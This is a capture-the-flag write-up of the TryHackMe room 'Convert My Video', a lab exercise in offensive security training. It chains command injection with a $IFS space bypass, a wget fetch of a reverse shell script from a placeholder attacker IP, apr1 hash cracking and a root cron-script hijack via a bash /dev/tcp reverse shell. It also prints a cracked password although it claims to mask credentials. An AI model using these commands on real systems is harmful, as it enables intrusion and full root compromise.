# TryHackMe — Convert My Video

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** OS command injection, `$IFS` filter bypass, Apache `.htpasswd` hash cracking, process monitoring (pspy), writable cron script hijacking

> This writeup redacts/masks credential and flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Convert My Video is an easy-rated Linux room centered on a video conversion web tool that passes user input directly into a shell command. Command injection is confirmed and weaponized to deliver a reverse shell, using the `$IFS` variable as a stand-in for a literal space character (a common way to dodge naive input filters that block spaces). From the resulting foothold, an Apache basic-auth credentials file is found and cracked, though the real privilege escalation path comes from observing running processes with `pspy64` — revealing a root-owned cron job executing a writable script.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp open  http    Apache httpd 2.4.29
```

### Web Application — Command Injection

The site on port 80 offered a video conversion tool with an input field (likely accepting a filename or URL to be passed to an underlying conversion utility like `ffmpeg`). Testing it through Burp Suite confirmed the input was being passed unsanitized into a shell command, allowing **OS command injection**.

## Initial Access

### Bypassing Space Filtering with `$IFS`

Many simple command injection filters block literal space characters to prevent obvious multi-argument commands. This is trivially bypassed using the shell's **`$IFS`** (Internal Field Separator) variable, which — when unset or at its default value — expands to whitespace, effectively substituting for a literal space without ever typing one:

```bash
wget${IFS}http://<attacker-ip>:1234/rev.sh
```

A reverse shell script was staged on a local Python web server:

```bash
python3 -m http.server 1234
```

The injection was used to fetch, make executable, and run the script, all via the same `$IFS` substitution technique:

```bash
chmod${IFS}777${IFS}rev.sh
bash${IFS}rev.sh
```

With a listener running on the attacker machine, this returned a reverse shell. The session was stabilized by setting the `TERM` and shell `tty` appropriately (e.g. via the standard `python3 -c 'import pty; pty.spawn("/bin/bash")'` plus `stty` adjustments).

`user.txt` was retrieved from the relevant home directory.

### Credential Discovery

Browsing an `admin` directory on the filesystem revealed an Apache-style `.htpasswd`-formatted credential:

```
itsmeadmin : $apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/
```

This is an **Apache MD5 (`apr1`)** password hash format, used historically for HTTP Basic Authentication. It was cracked offline (e.g. with Hashcat mode 1600, or John the Ripper) against a common wordlist, recovering:

```
itsmeadmin : jessie
```

(While useful for confirming account details, this credential pair did not itself turn out to be required for the main privilege escalation route taken.)

## Privilege Escalation

**`pspy64`** (a tool for observing running processes without requiring root privileges) was uploaded and run to monitor the system's background activity:

```bash
./pspy64
```

This revealed a cron job, running as root, that periodically executed a script — **`clean.sh`** — located in a directory the current user had write access to.

### Exploitation

The script's contents were overwritten with a reverse shell payload:

```bash
echo 'bash -i >& /dev/tcp/<attacker-ip>/<port> 0>&1' > clean.sh
```

With a listener running on the attacker machine, waiting for the cron job's next scheduled execution caused the overwritten script to run as root, returning a fully privileged reverse shell. `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| OS command injection in the video conversion tool | User-supplied input was passed directly into a shell command with no sanitization | Never construct shell commands from user input; use parameterized library calls or strict allow-listing of expected input formats instead |
| Space-filtering bypass via `$IFS` | A naive filter attempted to block literal spaces, trivially defeated with shell variable substitution | Filtering individual characters is not a reliable defense against command injection; the underlying injection must be eliminated rather than patched around |
| Crackable Apache credential hash | A weak password was protected only by an MD5-based (`apr1`) hash, crackable with common wordlists | Enforce strong, unique passwords; consider modern authentication mechanisms over legacy HTTP Basic Auth with `.htpasswd` |
| Writable, cron-scheduled script | `clean.sh` ran as root on a schedule but was writable by a lower-privileged user | Apply strict file permissions on any script executed by a privileged cron job, readable/writable only by the owning account |

## Tools Used

- `nmap` — port/service scanning
- Burp Suite — command injection discovery and exploitation
- Python's built-in HTTP server — reverse shell payload staging
- `netcat` — reverse shell listener
- Hashcat / John the Ripper — Apache `apr1` hash cracking
- `pspy64` — unprivileged process monitoring
